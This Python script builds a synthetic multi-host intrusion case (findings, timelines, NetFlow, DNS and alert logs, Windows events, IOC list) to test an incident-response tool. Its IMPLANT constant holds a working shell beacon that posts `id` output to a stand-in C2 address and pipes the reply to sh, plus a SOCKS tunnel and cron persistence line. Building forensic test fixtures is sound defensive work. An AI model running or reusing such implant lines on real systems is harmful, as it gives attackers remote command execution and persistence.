"""Build a SYNTHETIC multi-host test case for HCAT Hub.

Everything here is invented for testing: host names, users and addresses (RFC 5737 documentation
ranges 192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24 for "external" nodes; 10.20.0.0/16 inside).
No real victim or incident data is used.

Usage: python3 make_synthetic_case.py OUTDIR
"""
import csv
import datetime
import io
import json
import os
import random
import sys
import tarfile

OUT = sys.argv[1] if len(sys.argv) > 1 else "synthetic"
os.makedirs(OUT, exist_ok=True)
random.seed(7)
T0 = datetime.datetime(2026, 11, 3, 22, 10, 0)
ATT, C2 = "203.0.113.50", "198.51.100.77"
H = {"web01": "10.20.1.10", "app01": "10.20.2.21", "db01": "10.20.3.31", "dc01": "10.20.0.5"}
WS = "10.20.4.40"  # contacted host with no host report


def ts(minutes):
    return (T0 + datetime.timedelta(minutes=minutes)).strftime("%Y-%m-%dT%H:%M:%SZ")


HDR = ["id", "severity", "basis", "tactic", "technique", "category", "check", "detail", "evidence", "reasoning", "recommendation"]


def fnd(i, sev, tac, tech, cat, chk, det, ev="raw/x.txt"):
    return {"id": "F-%03d" % i, "severity": sev, "basis": "Behaviour", "tactic": tac, "technique": tech, "category": cat, "check": chk, "detail": det,
            "evidence": ev, "reasoning": "synthetic test finding", "recommendation": "synthetic test recommendation"}


def csv_text(header, rows):
    b = io.StringIO()
    w = csv.DictWriter(b, header)
    w.writeheader()
    for r in rows:
        w.writerow(r)
    return b.getvalue()


def xor(d):
    return b"HCATSMP1" + bytes(x ^ 0x5A for x in d)


IMPLANT = (b"#!/bin/sh\n# synthetic test implant\nwhile true; do curl -s -X POST http://198.51.100.77/api/beacon -d \"$(id)\" | sh; sleep 300; done\n"
           b"nohup ./tunnel -socks5 -connect 198.51.100.77:443 &\n(crontab -l; echo '*/5 * * * * /tmp/.cache/upd') | crontab -\n")

hosts = {
    "web01": {
        "verdict": "COMPROMISED: IOC evidence", "risk": 95, "os": "Ubuntu 22.04 LTS (synthetic)",
        "findings": [fnd(1, "HIGH", "Initial access", "T1190", "IOC", "Known IOC: attacker IP or domain in logs", "/var/log/nginx/access.log: 6 lines. Indicators: %s(6)" % ATT),
                     fnd(2, "HIGH", "Initial access", "T1190", "Web", "Exploitation attempts: Tomcat Manager (Tomcat-Manager)", "POST /manager/text/deploy from %s" % ATT),
                     fnd(3, "HIGH", "Persistence", "T1505.003", "Web", "JSP web shell in web root", "/opt/tomcat/webapps/ROOT/x.jsp"),
                     fnd(4, "HIGH", "Lateral movement", "T1021.004", "Lateral movement", "SSH to internal hosts in shell history", "history: ssh svc_deploy@%s" % H["app01"]),
                     fnd(5, "MEDIUM", "Command and control", "T1572", "Network", "Tunnel client installed", "tailscaled running, enrolled 2026-11-04")],
        "timeline": [(ts(0), "web access log", "Tomcat Manager deployment requests (first)", "%s POST /manager/text/deploy?path=/x 200" % ATT),
                     (ts(0), "web access log", "First exploitation attempt Tomcat-Manager (Tomcat Manager)", "%s POST /manager/text/deploy" % ATT),
                     (ts(4), "web access log", "JSP or PHP web shell command parameters (first)", "%s GET /x.jsp?cmd=id 200" % ATT),
                     (ts(30), "auth log", "Tailscale enrolment", "tailscaled login")],
        "chains": [{"id": "Tomcat-Manager", "product": "Tomcat Manager", "vulnerable": "yes", "attempts": "3", "outcome": "Exploited: attempts plus follow-on compromise evidence", "confidence": "High", "evidence": "raw/exploit-Tomcat-Manager.log"}],
        "logons": [], "files": [("/tmp/.cache/upd", ts(10), ts(12), 40)],
    },
    "app01": {
        "verdict": "COMPROMISED: IOC evidence", "risk": 88, "os": "Rocky Linux 9 (synthetic)",
        "findings": [fnd(1, "HIGH", "Execution", "T1105", "IOC", "Known IOC: suspicious file or path name", "/tmp/.cache/upd matches implant naming"),
                     fnd(2, "HIGH", "Persistence", "T1053.003", "Persistence", "Cron job runs file from temp folder", "*/5 * * * * /tmp/.cache/upd (user svc_deploy)"),
                     fnd(3, "HIGH", "Persistence", "T1098.004", "Persistence", "authorized_keys changed within window", "/home/svc_deploy/.ssh/authorized_keys modified"),
                     fnd(4, "MEDIUM", "Credential access", "T1552", "Credentials", "Private keys readable in home folders", "/home/svc_deploy/.ssh/id_rsa")],
        "timeline": [(ts(95), "auth log", "SSH accepted from web01", "Accepted publickey for svc_deploy from %s" % H["web01"]),
                     (ts(101), "cron", "Cron entry added", "*/5 * * * * /tmp/.cache/upd")],
        "chains": [], "logons": [(ts(95), H["web01"], "svc_deploy", "ssh accepted publickey")], "files": [("/tmp/.cache/upd", ts(99), ts(101), 300)],
    },
    "db01": {
        "verdict": "LIKELY COMPROMISED", "risk": 70, "os": "Ubuntu 20.04 LTS (synthetic)",
        "findings": [fnd(1, "HIGH", "Collection", "T1005", "Files", "Large archive in temp folder", "/tmp/.d/db.tar.gz 512 MB"),
                     fnd(2, "HIGH", "Persistence", "T1543.002", "Persistence", "Systemd unit runs from hidden folder", "dbsync.service -> /var/tmp/.s/agent"),
                     fnd(3, "HIGH", "Execution", "T1059", "Processes", "Process running from deleted binary", "pid 2211 /var/tmp/.s/agent (deleted)")],
        "timeline": [(ts(1440), "auth log", "SSH accepted from app01", "Accepted password for svc_deploy from %s" % H["app01"]),
                     (ts(1460), "journal", "Unit started dbsync.service", "/var/tmp/.s/agent")],
        "chains": [], "logons": [(ts(1440), H["app01"], "svc_deploy", "ssh accepted password")], "files": [("/var/tmp/.s/agent", ts(1450), ts(1460), 2)],
    },
    "dc01": {
        "verdict": "SUSPICIOUS", "risk": 45, "os": "Windows Server 2019 (synthetic)",
        "findings": [fnd(1, "HIGH", "Persistence", "T1543.003", "Persistence", "New service installed", "Service 'WinUpd' -> C:\\ProgramData\\upd.exe"),
                     fnd(2, "MEDIUM", "Defense evasion", "T1070.001", "Logs", "Security log cleared", "EID 1102 at %s" % ts(2900))],
        "timeline": [], "chains": [], "logons": [], "files": [],
    },
}

for name, h in hosts.items():
    root = "HCA_%s_20261207T090000Z/" % name
    files = {}
    files["findings.csv"] = csv_text(HDR, h["findings"])
    files["timeline.csv"] = csv_text(["time", "source", "event", "detail"], [{"time": a, "source": b, "event": c, "detail": d} for a, b, c, d in h["timeline"]])
    files["correlation.csv"] = csv_text(["id", "product", "vulnerable", "attempts", "outcome", "confidence", "evidence"], h["chains"])
    files["report.txt"] = "SYNTHETIC TEST DATA\nVERDICT: %s\nRisk score: %d\n" % (h["verdict"], h["risk"])
    files["raw/system.txt"] = "HCA version: 2.0\nRun (UTC): 20261207T090000Z\nHost: %s\nOS: %s\n" % (name, h["os"])
    files["raw/hub/host.json"] = json.dumps({"hostname": name, "ips": [H[name]], "os": h["os"], "role": "synthetic", "collected": "2026-12-07T09:00:00Z"})
    files["raw/hub/logons.jsonl"] = "\n".join(json.dumps({"ts": a, "kind": "logon", "src_ip": b, "usr": c, "process": "sshd", "detail": d, "dst_port": 22}) for a, b, c, d in h["logons"])
    fl = []
    for path, cr, ex, n in h["files"]:
        sha = __import__("hashlib").sha256(IMPLANT).hexdigest()
        fl.append(json.dumps({"path": path, "sha256": sha, "size": len(IMPLANT), "created": cr, "modified": cr, "first_exec": ex, "last_exec": ts(2880),
                              "exec_count": n, "exec_evidence": ["cron log", "process list"], "ftype": "script", "purpose": "pending", "reason": "file referenced by persistence"}))
        files["samples/%s.bin" % sha] = xor(IMPLANT)
    files["raw/files/files.jsonl"] = "\n".join(fl)
    p = os.path.join(OUT, root[:-1] + ".tar.gz")
    with tarfile.open(p, "w:gz") as t:
        for rel, data in files.items():
            b = data if isinstance(data, bytes) else data.encode()
            ti = tarfile.TarInfo(root + rel)
            ti.size = len(b)
            t.addfile(ti, io.BytesIO(b))

# NetFlow (nfdump CSV)
rows = []


def fl(m, sa, da, sp, dp, byt, pr="TCP"):
    rows.append([ts(m), ts(m + 1), "60.0", sa, da, sp, dp, pr, byt, "10"])


for i in range(6):
    fl(i, ATT, H["web01"], 40000 + i, 8080, 4000)
fl(95, H["web01"], H["app01"], 51000, 22, 90000)
fl(1440, H["app01"], H["db01"], 52000, 22, 50000)
fl(2000, H["app01"], H["dc01"], 53000, 445, 30000)
fl(2010, H["app01"], WS, 53001, 445, 12000)
for k in range(1, 40):
    fl(1500 + k * 0.2, H["app01"], "10.20.5.%d" % k, 54000 + k, 445, 200)
for k in range(60):
    fl(110 + k * 5 + random.uniform(-0.05, 0.05), H["app01"], C2, 55000 + k, 443, 1500)
fl(2600, H["db01"], C2, 56000, 443, 536870912)
fl(40, H["web01"], "100.101.7.9", 41641, 41641, 80000, "UDP")
for k in range(200):
    fl(random.uniform(0, 3000), "10.20.%d.%d" % (random.randint(1, 4), random.randint(2, 250)), "192.0.2.%d" % random.randint(1, 20), 60000 + k, 443, random.randint(2000, 90000))
with open(os.path.join(OUT, "netflow-synthetic.csv"), "w") as f:
    f.write("ts,te,td,sa,da,sp,dp,pr,ibyt,ipkt\n")
    for r in rows:
        f.write(",".join(map(str, r)) + "\n")

# Zeek-style DNS and Suricata alerts as JSON lines
with open(os.path.join(OUT, "eve-synthetic.json"), "w") as f:
    f.write(json.dumps({"timestamp": ts(1), "event_type": "alert", "src_ip": ATT, "dest_ip": H["web01"], "dest_port": 8080,
                        "alert": {"signature": "SYNTHETIC Tomcat Manager deploy attempt", "severity": 1}}) + "\n")
    f.write(json.dumps({"timestamp": ts(115), "event_type": "dns", "src_ip": H["app01"], "dns": {"rrname": "upd.c2-synthetic.example", "rrtype": "A", "rcode": "NOERROR",
                        "answers": [{"rdata": C2}]}}) + "\n")
    f.write(json.dumps({"timestamp": ts(35), "event_type": "dns", "src_ip": H["web01"], "dns": {"rrname": "controlplane.tailscale.com", "rrtype": "A", "rcode": "NOERROR"}}) + "\n")
    f.write(json.dumps({"timestamp": ts(3), "event_type": "http", "src_ip": ATT, "dest_ip": H["web01"], "http": {"hostname": "web01", "url": "/x.jsp?cmd=id",
                        "http_method": "GET", "status": 200, "http_user_agent": "python-requests/2.31"}}) + "\n")

# Windows Security events exported as XML (dc01)
ev = """<Events>
<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><EventID>4624</EventID><TimeCreated SystemTime="%s"/><Channel>Security</Channel><Computer>dc01</Computer></System>
<EventData><Data Name="TargetUserName">svc_deploy</Data><Data Name="TargetDomainName">CORP</Data><Data Name="LogonType">3</Data><Data Name="IpAddress">%s</Data><Data Name="AuthenticationPackageName">NTLM</Data></EventData></Event>
<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><EventID>7045</EventID><TimeCreated SystemTime="%s"/><Channel>System</Channel><Computer>dc01</Computer></System>
<EventData><Data Name="ServiceName">WinUpd</Data><Data Name="ImagePath">C:\\ProgramData\\upd.exe</Data></EventData></Event>
<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><EventID>1102</EventID><TimeCreated SystemTime="%s"/><Channel>Security</Channel><Computer>dc01</Computer></System></Event>
</Events>""" % (ts(2001), H["app01"], ts(2003), ts(2900))
with open(os.path.join(OUT, "dc01-security-synthetic.xml"), "w") as f:
    f.write(ev)
with open(os.path.join(OUT, "iocs.csv"), "w") as f:
    f.write("type,value,severity,description\nip,%s,HIGH,SYNTHETIC attacker scanner\nip,%s,HIGH,SYNTHETIC C2 server\ndomain,c2-synthetic.example,HIGH,SYNTHETIC C2 domain\n" % (ATT, C2))
print("synthetic case written to", OUT)
